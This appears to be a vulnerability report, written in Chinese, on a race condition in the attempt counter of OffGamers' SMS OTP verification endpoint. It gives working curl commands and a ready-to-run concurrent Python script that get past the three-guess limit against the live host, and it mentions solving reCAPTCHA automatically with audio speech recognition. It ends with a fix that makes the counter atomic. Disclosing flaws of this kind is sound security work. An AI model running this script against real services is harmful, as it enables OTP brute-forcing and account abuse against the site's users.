# OffGamers sls 短信 OTP 校验：尝试次数 check-then-act 并发放大

## 结论
`POST https://sls.offgamers.com/user/sms/otp/verify` 的失败计数是「先查再改」而非原子自增。
串行时单个 challenge 只允许 3 次求值（第 3 次起 429/41018），并发时多个请求可同时通过阈值检查，
20 路并发下实测有效求值 10 次（10×400/41012 + 10×429），10 路并发下 10 次全部被求值（7×41012 + 3×41013 Token has expired，0×429）。

影响：结合 `is_test`+`otp_platform=whatsapp` 分支（sm 号段被拒 41016 时仍下发 SignUpChallenge），
每个 reCAPTCHA 挑战内可获得约 3 倍于设计上限的 OTP 猜测次数；单 challenge 限额也不再是真正的 3 次。

## 前置
1. 一次性 reCAPTCHA v2 token（服务端真校验；Playwright chromium + 音频 ASR 可铸）。重复使用同一 token → 400「Too many request attempted」。
2. 任一未封禁手机号；无需持有其真实 OTP。
3. 直连目标（`curl --noproxy '*'` / `urllib ProxyHandler({})`），避免本机代理伪造回显。

## 步骤 1：取 SignUpChallenge
```bash
curl -sS --noproxy '*' -X POST 'https://sls.offgamers.com/user/phone_number/validate' \
  -H 'Content-Type: application/json' \
  -d '{"account_type":"personal","otp_platform":"whatsapp","is_test":true,
       "dialing_code":"+44","phone":"7480740601","country_code":"GB",
       "recaptcha_token":"<REDACTED>"}'
```
期望：
```json
HTTP 200 {"code":2000,"payload":{"is_challenge":true,"action":"SignUpChallenge",
  "challenge_type":"sms_otp","reference":"<ref>","session_token":"<token>"}}
```
对照：同号 `otp_platform=sms` → 400/41016 not a valid mobile number；短时间内第 3 次 validate → 429/41021 Too frequent token request。

## 步骤 2：串行基线（证明阈值 = 3）
对同一 `session_token` 连投 12 个互不相同的 6 位错码：
```bash
for i in $(seq -w 1 12); do
  curl -sS --noproxy '*' -o /dev/null -w "%{http_code} %{time_total}\n" \
    -X POST 'https://sls.offgamers.com/user/sms/otp/verify' \
    -H 'Content-Type: application/json' \
    -d "{\"session_token\":\"<token>\",\"value\":\"90${i}11\",\"action\":\"SignUpChallenge\",
         \"dialing_code\":\"+44\",\"phone\":\"7480740601\",\"country_code\":\"GB\"}"
  sleep 1
done
```
期望：
- #1、#2 → `400 {"code":4002,"messages":[{"code":41012,"text":"Validation error: Invalid code."}]}`
- #3 起连续 10 条 → `429 {"code":4291,"messages":[{"code":41018,"text":"Too Many Requests: Exceed attempts limit. #001"}]}`

## 步骤 3：并发判据（证明非原子）
换一个**新鲜** challenge，用 Barrier 同步发出 20 条不同错码（示例脚本，零依赖）：

```python
#!/usr/bin/env python3
import json, random, threading, urllib.request, collections

BASE = "https://sls.offgamers.com"
SESSION_TOKEN = "<fresh session_token>"   # 必须是未被锁定的新 challenge
PHONE, DIAL, CC = "7480740601", "+44", "GB"
N = 20

opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连

def post(path, body):
    req = urllib.request.Request(BASE + path, data=json.dumps(body).encode(),
                                 headers={"Content-Type": "application/json",
                                          "User-Agent": "Mozilla/5.0"})
    try:
        r = opener.open(req, timeout=15)
        return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")

def verify(code):
    return post("/user/sms/otp/verify", {
        "session_token": SESSION_TOKEN, "value": code, "action": "SignUpChallenge",
        "dialing_code": DIAL, "phone": PHONE, "country_code": CC})

barrier = threading.Barrier(N)
out = []
lock = threading.Lock()

def worker(i):
    barrier.wait()                       # 保证同时发出
    st, body = verify("%06d" % random.randint(0, 999999))
    with lock:
        out.append((st, body))

ts = [threading.Thread(target=worker, args=(i,)) for i in range(N)]
[t.start() for t in ts]; [t.join() for t in ts]

c = collections.Counter((s, json.loads(b).get("messages", [{}])[0].get("code") if b.startswith("{") else None)
                        for s, b in out)
print(c)
```

判据：
- 命中：`41012 Invalid code` 的条数显著大于 2（实测 20 路 = 10 条；10 路 = 7 条 41012 + 3 条 41013 Token has expired、0 条 429）。
- 未命中（结论不成立）：并发 N 路时恰好只有 2 条 41012，其余全部 429。

响应码语义：
| HTTP | code | 含义 |
|---|---|---|
| 400 | 41012 | Invalid code（本条被真正求值） |
| 400 | 41013 | Token has expired（challenge 已废） |
| 429 | 41018 | Exceed attempts limit（被计数拦下） |
| 400 | 4002 | 参数/校验错误外壳 |

## 步骤 4：辅助对照
1. **锁定按 challenge 隔离**：用同一手机号重新 validate 拿新 challenge，首投一条错码 → `400/41012`（旧 challenge 仍 429）⇒ 不是按手机号/全局锁定，每个 challenge 各自有预算。
2. **resend 不重置计数**：锁定后 `POST /user/sms/otp/resend` body `{"session_token":"<t>","action":"SignUpChallenge","dialing_code":"+44","phone":"...","country_code":"GB"}` → 200，返回同一 session_token/reference；随后 verify 仍 429/41018。

## 常见失败原因
- 并发数太小（≤3）或请求被串行化（连接复用/网关排队）：看不出放大效应，必须用 Barrier 同时发出。
- 复用了已锁定的 session_token：全 429，无法区分是计数拦下还是并发没打出去。
- 走了系统代理/TUN：CloudFront 回包被改写，状态码不可信。
- reCAPTCHA token 重复使用：validate 直接 400，拿不到 challenge。

## 修复建议
失败计数改为原子操作（Redis `INCR` 后判阈值 / 单条 SQL 条件更新 `WHERE attempts < 3`），
并将 challenge 状态置为「求值中」以串行化同 challenge 的校验请求。